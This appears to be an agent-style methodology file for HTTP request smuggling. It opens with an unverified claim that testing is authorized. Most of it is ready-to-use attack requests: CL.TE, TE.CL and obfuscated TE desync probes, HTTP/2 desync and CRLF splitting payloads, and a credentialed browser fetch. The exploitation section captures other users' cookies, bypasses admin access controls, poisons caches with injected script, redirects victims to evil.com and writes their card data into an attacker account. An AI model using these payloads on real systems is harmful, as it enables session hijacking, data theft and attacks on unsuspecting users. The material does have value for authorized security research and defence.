# HTTP Request Smuggling — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **Reverse Proxy + Backend** — Any setup with load balancer/CDN in front of application server
2. **CL.TE Desync** — Front-end uses Content-Length, back-end uses Transfer-Encoding
3. **TE.CL Desync** — Front-end uses Transfer-Encoding, back-end uses Content-Length
4. **TE.TE Desync** — Both use Transfer-Encoding but parse obfuscated TE differently
5. **H2.CL/H2.TE** — HTTP/2 front-end, HTTP/1.1 back-end desync
6. **Request Splitting** — CRLF injection in HTTP/2 pseudo-headers causing request split
7. **Connection State Attacks** — Persistent connection reuse between proxy and backend

## Testing Methodology

### Step 1: Fingerprint Architecture
Identify proxy/CDN + backend combinations:
- Check `Server`, `Via`, `X-Served-By`, `X-Cache` headers
- Different behavior on HTTP/1.0 vs HTTP/1.1 vs HTTP/2
- CDN fingerprints: Cloudflare, Akamai, AWS ALB/ELB, Nginx, HAProxy, Varnish

### Step 2: CL.TE Detection

**Timing-based probe:**
```http
POST / HTTP/1.1
Host: target.com
Content-Length: 4
Transfer-Encoding: chunked

1
Z
Q
```
If timeout occurs → front uses CL (reads 4 bytes: "1\r\nZ"), back uses TE (waits for chunk terminator)

**Differential response probe:**
```http
POST / HTTP/1.1
Host: target.com
Content-Length: 6
Transfer-Encoding: chunked

0

X
```
Follow immediately with normal GET. If GET returns unexpected response → CL.TE confirmed.

### Step 3: TE.CL Detection

**Timing-based probe:**
```http
POST / HTTP/1.1
Host: target.com
Content-Length: 6
Transfer-Encoding: chunked

0

X
```
If timeout occurs → front uses TE (stops at 0 chunk), back uses CL (reads 6 bytes, waits for more)

**Differential response probe (from real writeup):**
```http
POST / HTTP/1.1
Host: target.com
Content-Length: 4
Transfer-Encoding : chunked

46
POST /nothing HTTP/1.1
Host: target.com
Content-Length: 15

x=1
0

```
Next request gets 404 for `/nothing` → TE.CL confirmed.
Use Turbo Intruder to send probe + 14 follow-up GETs.

### Step 4: Transfer-Encoding Obfuscation (TE.TE)

```http
Transfer-Encoding: chunked
Transfer-Encoding : chunked         (space before colon)
Transfer-Encoding: xchunked
Transfer-Encoding: chunked\r\n\t
Transfer-Encoding: x\nTransfer-Encoding: chunked
Transfer-Encoding: chunked\x00
Transfer-Encoding:chunked           (no space)
Transfer-Encoding:  chunked         (double space)
X: ignored\r\nTransfer-Encoding: chunked
Transfer-Encoding\r\n : chunked
```

### Step 5: Exploitation Techniques

**Internal header disclosure (from real writeup - hipotermia ATO):**
```http
POST /login HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded
Content-Length: [calculated]
Transfer-Encoding : chunked

B4
POST /login HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 300

onerror=
0

```
Next user's request appended to `onerror=` parameter.
Reflected endpoint shows internal headers: X-Forwarded-For, cookies, auth tokens.

**Account takeover via cookie capture (from real writeup):**
1. Smuggled request to endpoint that reflects a parameter
2. Parameter positioned at end of body
3. Next user's full request (including Session cookie) appended
4. Captured via redirect to attacker server or reflected response

**Bypass front-end access controls:**
```http
POST / HTTP/1.1
Host: target.com
Content-Length: [calculated]
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: target.com
X-Original-URL: /admin

```

**Poison web cache:**
```http
POST / HTTP/1.1
Host: target.com
Content-Length: [calculated]
Transfer-Encoding: chunked

0

GET /static/main.js HTTP/1.1
Host: target.com
Content-Length: 10

x=<script>alert(1)</script>
```
Cache stores poisoned response for static resource → XSS for all visitors.

**Open redirect via Host poisoning (from real writeup):**
```http
POST /login HTTP/1.1
Content-Length: [calculated]
Transfer-Encoding : chunked

B0
POST /login HTTP/1.1
Host: evil.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 100

x=
0

```
Next user gets `Location: http://evil.com/...` redirect.

**IDOR via smuggling (from real writeup - hipotermia IDOR):**
```http
POST / HTTP/1.1
Transfer-Encoding: chunked
Host: target.com
Content-Length: 70

0

POST /addCard/ATTACKER_USER_ID HTTP/1.1
x-ff: kk
```
Next user's card data stored under attacker's account.

### Step 6: HTTP/2 Smuggling

**H2.CL desync:**
```
:method: POST
:path: /
:authority: target.com
content-length: 0

GET /admin HTTP/1.1
Host: target.com
```

**H2.TE desync:**
```
:method: POST  
:path: /
:authority: target.com
transfer-encoding: chunked

0

GET /admin HTTP/1.1
Host: target.com
```

**Request splitting via CRLF in pseudo-headers:**
```
:method: GET
:path: / HTTP/1.1\r\nHost: target.com\r\n\r\nGET /admin HTTP/1.1\r\nHost: target.com
:authority: target.com
```

**H2 connection smuggling:**
```
:method: POST
:path: /
content-length: 4

xxxx
GET /admin HTTP/1.1
Host: internal-only.target.com
```

### Step 7: HTTP/1.0 Downgrade
```http
POST / HTTP/1.0
Host: target.com
Content-Length: [calculated]
Transfer-Encoding: chunked
```
May bypass SAML/SSO protections or trigger different routing.

## Advanced Techniques

### Client-Side Desync
Poison browser's connection to target via same-site page:
1. Find endpoint that reflects part of request in response
2. Use browser's connection pooling (HTTP/1.1 keep-alive)
3. JavaScript issues first request with smuggled prefix
4. Browser reuses connection, smuggled prefix prepends to next request

### Browser-Powered Desync
```javascript
fetch('https://target.com/vulnerable', {
  method: 'POST',
  body: 'GET /admin HTTP/1.1\r\nHost: target.com\r\n\r\n',
  mode: 'no-cors',
  credentials: 'include'
});
```

### Pause-Based Desync
Send complete headers + partial body → server starts processing → send rest:
1. Connect, send headers with CL: X
2. Wait for server to start processing (timeout triggers)
3. Send remaining body which becomes next request

## Tools
- Burp Suite: HTTP Request Smuggler extension
- Turbo Intruder: for high-speed probe/follow-up sequences
- smuggler.py: automated detection
- h2csmuggler: HTTP/2 cleartext smuggling

## References
- 20 HTTP smuggling writeups catalogued from bug bounty reports
- TE.CL account takeover via cookie capture (hipotermia - session hijack)
- CL.TE IDOR via request rewriting (hipotermia - cross-account data write)
- CL.TE internal header disclosure (memn0ps - revealing front-end rewriting)
- Null byte buffer overflow memory leak ($40K bounty, Sam Curry)
